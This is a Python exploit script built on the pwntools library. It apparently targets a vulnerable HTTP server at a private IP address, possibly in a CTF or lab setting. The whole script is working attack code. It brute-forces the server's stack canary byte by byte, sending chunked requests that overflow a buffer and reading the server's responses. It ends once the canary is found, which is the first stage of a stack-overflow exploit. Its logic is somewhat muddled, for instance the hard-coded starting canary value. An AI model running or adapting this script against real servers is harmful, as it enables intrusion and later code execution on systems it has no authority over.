# adopted from m4drat exploit
from __future__ import print_function
from pwn import *
import argparse
import struct
import time
import sys

SERVER_ADDRESS = "10.37.1.73"
SERVER_PORT = 6767

# CANARY = 0xAFC116581E55C500 # rsp+0x1058
CANARY_OFFSET = 5065 
# header buffer size (0x400) discard buffer size (0x1000)

BASE_PAYLOAD = b"""
GET / HTTP/1.1
Host: 10.37.1.73
Transfer-Encoding: chunked\r\n\r\n""" 
# 55-byte base payload


context.update(arch="amd64", os="linux")
context.log_level = "error"

def ByteToHex(byteStr):
    if isinstance(byteStr, str):
        byteStr = byteStr.encode()
    return "".join(f"\\x{b:02x}" for b in byteStr)

def find_canary():
    canary = p64(0x844428ade4020000)
    for i in range(8):
        for byte in range(0,256):
            ps = remote(SERVER_ADDRESS, SERVER_PORT)
            raw = (byte).to_bytes(1, byteorder="little")
            ps.send(BASE_PAYLOAD + b'A' * CANARY_OFFSET + canary + raw)
            sleep(1)
            try:
                data = ps.recv(1024) 
                print(data)
                sleep(1)
                if (ps.connected(direction="recv")): # check if connection is active 
                    print(
                        "[+] canary[%s] = '\\x%s'\n"
                        % (hex(len(canary)), hex(byte)[2:].rjust(2, "0")), canary
                    )
                    
                    ps.close()

                    canary += raw
                    print("try executed")
                    break
                else: 
                    sys.stdout.write(
                                        '\033[A[-] Trying canary: "%s\\x%s"\n'
                                        % (ByteToHex(canary), hex(byte)[2:].rjust(2, "0"))
                                    )
                    sys.stdout.flush()
                    print("else executed")
            except:
                sys.stdout.write(
                    '\033[A[-] Trying canary: "%s\\x%s"\n'
                    % (ByteToHex(canary), hex(byte)[2:].rjust(2, "0"))
                )
                sys.stdout.flush()
                print("except executed")

            ps.close()

    print("canary is", canary)
    ps.close()
    return canary



print("[?] Bruteforcing canary")
canary = find_canary()
print('[+] Found canary: "%s"' % canary)
